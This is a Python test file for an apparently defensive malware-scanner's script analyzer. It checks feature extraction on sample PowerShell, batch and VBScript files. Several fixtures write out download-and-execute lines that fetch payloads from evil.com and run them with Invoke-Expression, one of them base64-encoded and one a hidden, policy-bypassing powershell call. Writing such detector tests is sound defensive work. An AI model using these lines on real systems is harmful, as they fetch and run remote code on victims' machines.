from __future__ import annotations

from pathlib import Path

from malguard.analyzers.script.analyzer import ScriptAnalyzer
from malguard.analyzers.script.features import (
    DANGEROUS_POWERSHELL_CMDLETS,
    ENCODING_PATTERNS,
    NETWORK_PATTERNS,
    extract_script_features,
)
from malguard.common.constants import SCRIPT_EXTENSIONS


class TestScriptAnalyzer:
    def test_file_type(self) -> None:
        assert ScriptAnalyzer().file_type == "script"

    def test_supported_extensions(self) -> None:
        analyzer = ScriptAnalyzer()
        assert ".ps1" in analyzer.supported_extensions
        assert analyzer.supported_extensions == SCRIPT_EXTENSIONS


class TestScriptFeatures:
    def test_dangerous_cmdlets_populated(self) -> None:
        assert "invoke-expression" in DANGEROUS_POWERSHELL_CMDLETS
        assert "invoke-webrequest" in DANGEROUS_POWERSHELL_CMDLETS
        assert len(DANGEROUS_POWERSHELL_CMDLETS) > 15

    def test_encoding_patterns_populated(self) -> None:
        assert len(ENCODING_PATTERNS) > 0

    def test_network_patterns_populated(self) -> None:
        assert len(NETWORK_PATTERNS) > 0

    def test_extract_powershell_malware(self, tmp_path: Path) -> None:
        file_path = tmp_path / "malicious.ps1"
        content = b"""$client = New-Object System.Net.WebClient
$url = "http://evil.com/payload.exe"
$data = $client.DownloadData($url)
$bytes = [System.Text.Encoding]::ASCII.GetString($data)
Invoke-Expression $bytes
"""
        file_path.write_bytes(content)
        features = extract_script_features(file_path)
        assert features["has_network_indicator"] is True
        assert features["num_network_indicators"] > 0
        assert features["has_iex"] is True
        assert features["has_download"] is True

    def test_extract_powershell_encoded(self, tmp_path: Path) -> None:
        # The base64 payload is one long token; split across adjacent literals so
        # the line fits. Concatenation order is the byte order, so this is the
        # same string, not a reformatted one.
        content = (
            b'$encoded = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUA'
            b'AbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbA'
            b'AuAGMAbwBtAC8AcABhAHkAbABvAGEAZAAuAGUAeABlACcAKQA='
            b'"\n'
            b"iex $encoded\n"
        )
        file_path = tmp_path / "encoded.ps1"
        file_path.write_bytes(content)
        features = extract_script_features(file_path)
        assert features["has_encoded_payload"] is True
        assert features["has_base64"] is True

    def test_extract_benign_script(self, tmp_path: Path) -> None:
        file_path = tmp_path / "benign.ps1"
        content = b"""Get-ChildItem -Path C:\\Users
Get-Service | Where-Object {$_.Status -eq "Running"}
Write-Host "System check complete"
"""
        file_path.write_bytes(content)
        features = extract_script_features(file_path)
        assert features["dangerous_cmdlet_count"] == 0
        assert features["has_encoded_payload"] is False

    def test_extract_bat_file(self, tmp_path: Path) -> None:
        file_path = tmp_path / "test.bat"
        content = b"""@echo off
powershell -exec bypass -nop -w hidden -c "iex (new-object net.webclient).downloadstring('http://evil.com/payload.ps1')"
"""
        file_path.write_bytes(content)
        features = extract_script_features(file_path)
        assert features["dangerous_cmdlet_count"] >= 1

    def test_extract_vbs_file(self, tmp_path: Path) -> None:
        file_path = tmp_path / "test.vbs"
        content = b'Set objShell = CreateObject("WScript.Shell")\n'
        content += b'objShell.Run "powershell -noexit -c ""Write-Host \'test\'""", 0, False\n'
        file_path.write_bytes(content)
        features = extract_script_features(file_path)
        assert features["dangerous_cmdlet_count"] > 0

    def test_extract_nonexistent(self) -> None:
        features = extract_script_features(Path("/nonexistent/test.ps1"))
        assert features["file_size"] == 0
        assert features["line_count"] == 0
